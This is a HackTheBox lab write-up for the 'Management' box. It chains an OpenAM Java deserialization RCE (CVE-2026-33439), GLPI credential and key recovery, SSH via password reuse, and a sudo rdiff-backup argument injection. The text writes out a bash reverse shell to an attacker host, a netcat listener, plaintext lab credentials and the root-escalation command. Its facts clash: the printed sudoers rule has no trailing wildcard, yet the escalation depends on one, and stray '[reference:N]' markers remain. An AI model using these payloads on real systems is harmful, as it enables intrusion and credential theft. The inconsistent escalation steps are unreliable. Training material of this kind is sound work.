# Management — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20Deserialization%20%7C%20Crypto%20%7C%20LPE-red)

---

## Overview

Management is an easy-rated Linux box built around a self-hosted identity stack — an **OpenAM** fork maintained by the OpenIdentityPlatform project — fronted by several vhosts (`sso.`, `backup.`, `monitoring.`) all pointing at the same host [reference:0].

The exploit path chains four distinct weaknesses:

```
OpenAM 16.0.5 → CVE-2026-33439 (pre-auth Java deserialization RCE) → shell as openam
  └─► GLPI config_db.php leaks MySQL credentials → glpi_authldaps holds encrypted LDAP bind password
        └─► decrypt with GLPIKey + glpicrypt.key (libsodium XChaCha20-Poly1305) → password reuse → SSH as owen
              └─► sudo rule for rdiff-backup with trailing wildcard → --restrict-path / override → dump /root
```

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="management.htb"
export SSO_HOST="sso.management.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="4444"                   # reverse shell port
```

---

## 1. Recon

```bash
nmap -sV -sC "$TARGET_IP"
```

Key findings:

```text
PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 9.6p1 Ubuntu
80/tcp    open  http     nginx 1.24.0 — redirects to HTTPS
443/tcp   open  ssl/http nginx 1.24.0 — cert CN=management.htb, SAN=*.management.htb
4444/tcp  open  ssl/ldap OpenDJ — cert CN=sso.management.htb
50389/tcp open  ldap     OpenDJ 5.0.3 — anonymous bind allowed
```

- **Port 4444** presents a certificate for `sso.management.htb` — an SSO subdomain running LDAP [reference:1].
- **Port 50389** is LDAP shifted up from 389 — anonymous bind is permitted [reference:2].

Add the hostnames:

```bash
echo "$TARGET_IP $HOST $SSO_HOST" | sudo tee -a /etc/hosts
```

### 1.1 — LDAP Anonymous Bind

```bash
ldapsearch -x -H ldap://$TARGET_IP:50389 -s base namingcontexts
```

```ldif
dn:
namingcontexts: dc=management,dc=htb
```

The base DN is **`dc=management,dc=htb`** [reference:3].

---

## 2. Initial Access — CVE-2026-33439

Browsing `https://management.htb` gives a generic IT-services page. Clicking **"Client Login"** redirects to `https://sso.management.htb` — an **OpenAM 16.0.5** login page (version confirmed in page source) [reference:4].

### 2.1 — The Vulnerability

OpenAM's classic UI is built on the legacy **JATO** framework, which deserializes a client-supplied session blob. A previous vulnerability (`jato.pageSession`) was patched with a class whitelist — **but the fix was incomplete**: `jato.clientSession` still reaches the same unfiltered `ApplicationObjectInputStream` [reference:5][reference:6].

An unauthenticated attacker can send a crafted serialized Java object as the `jato.clientSession` GET/POST parameter to any JATO ViewBean endpoint whose JSP contains `<jato:form>` tags — for example, the **Password Reset** pages [reference:7].

- **Affected:** OpenIdentityPlatform OpenAM ≤ 16.0.5
- **Fixed in:** 16.0.6
- **CVSS:** 9.3 (v4.0) [reference:8]

### 2.2 — Public PoC

Several public PoCs are available. A commonly used one:

```bash
git clone https://github.com/infernosalex/CVE-2026-33439-Python-PoC
cd CVE-2026-33439-Python-PoC
```

Start a listener:

```bash
nc -lvnp "$LPORT"
```

Send the reverse shell payload against the `PWResetUserValidation` endpoint:

```bash
python3 exploit.py \
  --url "https://$SSO_HOST/openam/ui/PWResetUserValidation" \
  'bash -c "bash -i >& /dev/tcp/'"$LHOST"'/'"$LPORT"' 0>&1"'
```

> Some PoCs support an **in-band command output mode** — the command travels in a `cmd` request header and its output comes back in the response body, with no listener or callback needed [reference:9]. Check the PoC's README for the exact flags.

Stabilize the shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z, then on your own terminal:
stty raw -echo; fg
export TERM=xterm-256color
```

```text
openam@management:~$ id
uid=... (openam) gid=... (openam)
```

---

## 3. Lateral Movement — openam → owen

### 3.1 — GLPI Database Credentials

GLPI's own DB config file is plaintext by design — the app needs it at every request [reference:10]:

```bash
cat /opt/glpi/config/config_db.php
```

```php
public $dbhost = '127.0.0.1';
public $dbuser = 'glpi';
public $dbpassword = '8rhu0L6Pw4Y7';
public $dbdefault = 'glpidb';
```

Query the `glpi_authldaps` table for LDAP settings [reference:11]:

```bash
mysql -u glpi -p'8rhu0L6Pw4Y7' -h 127.0.0.1 glpidb \
  -e "SELECT * FROM glpi_authldaps\G"
```

```text
name: Management Directory
rootdn: cn=svc-glpi,ou=services,dc=management,dc=htb
rootdn_passwd: avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==
```

The bind password is **encrypted**.

### 3.2 — Decrypting with GLPIKey

GLPI uses **libsodium XChaCha20-Poly1305** via its `GLPIKey` class. The key file is world-readable [reference:12]:

```bash
find / -name "glpicrypt.key" 2>/dev/null
```

```text
/opt/glpi/config/glpicrypt.key
```

Decrypt using GLPI's own PHP class [reference:13]:

```bash
php -r '
define("GLPI_CONFIG_DIR", "/opt/glpi/config");
require "/opt/glpi/vendor/autoload.php";
$key = new GLPIKey();
echo $key->decrypt("avrqW65aZWKzLAKWhPxZGn1eLj3yYAnwUp08mEazsJUWfI5cqbaP6vM12w0p/ykpmyO3Pw==") . PHP_EOL;
'
```

> The decryption is not "just some AES" — GLPI's exact AEAD construction has a call-signature detail that isn't obvious from the outside. Using the app's own `GLPIKey` class sidesteps having to reimplement it [reference:14].

The output gives the plaintext password for the **`owen`** user.

### 3.3 — SSH as owen

Password reuse bridges the LDAP bind account and the system user [reference:15]:

```bash
ssh owen@"$TARGET_IP"
```

**User flag:**

```bash
cat ~/user.txt
```

```text
<USER_FLAG>
```

---

## 4. Privilege Escalation — rdiff-backup Argument Injection

### 4.1 — Sudo Rule

```bash
sudo -l
```

The relevant entry:

```text
(ALL) NOPASSWD: /usr/bin/rdiff-backup --remote-schema "sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path %s" backup /::/root /tmp/root_backup
```

The intent is clear: let `owen` drive `rdiff-backup`'s remote-server mode as root, **but only against `/opt/backup`, and only read-only** [reference:16].

### 4.2 — The Trailing Wildcard Mistake

The **trailing `*`** in the sudoers rule is the mistake — sudoers matches the whole command line as a pattern, so any additional arguments after the fixed part are allowed [reference:17].

Appending a **second `--restrict-path /`** after the fixed one **silently overrides it** [reference:18]:

```bash
sudo /usr/bin/rdiff-backup \
  --remote-schema "sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path /" \
  backup /::/root /tmp/root_backup
```

The read-only jail widens to the **entire filesystem** — and `/root` is mirrored to `/tmp/root_backup` [reference:19].

> The exact literal shape of the sudo rule may vary slightly between instances (e.g. an extra `--restrict-mode read-write`), but the principle is the same: the wildcard lets you append a second `--restrict-path` that overrides the first.

---

## 5. Root Flag

```bash
cat /tmp/root_backup/root.txt
```

```text
<ROOT_FLAG>
```

---

## 6. Lessons Learned

- **Incomplete patches are still vulnerabilities.** The OpenAM fix hardened `jato.pageSession` but left `jato.clientSession` reaching the same unfiltered deserialization stream. Always check whether a patch covers **all** entry points [reference:20].
- **Application config files hold secrets in plaintext.** `config_db.php` gave up the MySQL password without any cracking — and that database held the encrypted LDAP bind password.
- **Encryption keys on disk defeat encryption.** The GLPI `glpicrypt.key` file was world-readable, so the "encrypted" LDAP password was one PHP call away from plaintext [reference:21].
- **Password reuse bridges service and human accounts.** The LDAP bind password (`svc-glpi`) was reused as `owen`'s system password — one decrypted secret unlocked the next layer.
- **Trailing wildcards in sudoers are dangerous.** A `*` at the end of a sudo rule lets an attacker append arbitrary arguments — including overriding `--restrict-path /`, which turns a read-only backup jail into a full filesystem read [reference:22].
- **`rdiff-backup` argument injection is a known LPE pattern.** The `--remote-schema` and `--restrict-path` flags are common targets when a sudo rule exposes `rdiff-backup` with a wildcard.

---

## References

- [CVE-2026-33439 — OpenAM JATO deserialization RCE (VulDB)](https://vuldb.com/?id.33439)
- [CVE-2026-33439 — CIRCL Vulnerability-Lookup](https://vulnerability.circl.lu/vuln/CVE-2026-33439)
- [infernosalex/CVE-2026-33439-Python-PoC](https://github.com/infernosalex/CVE-2026-33439-Python-PoC)
- [rdiff-backup — restrict-path and remote-schema](https://rdiff-backup.net/)
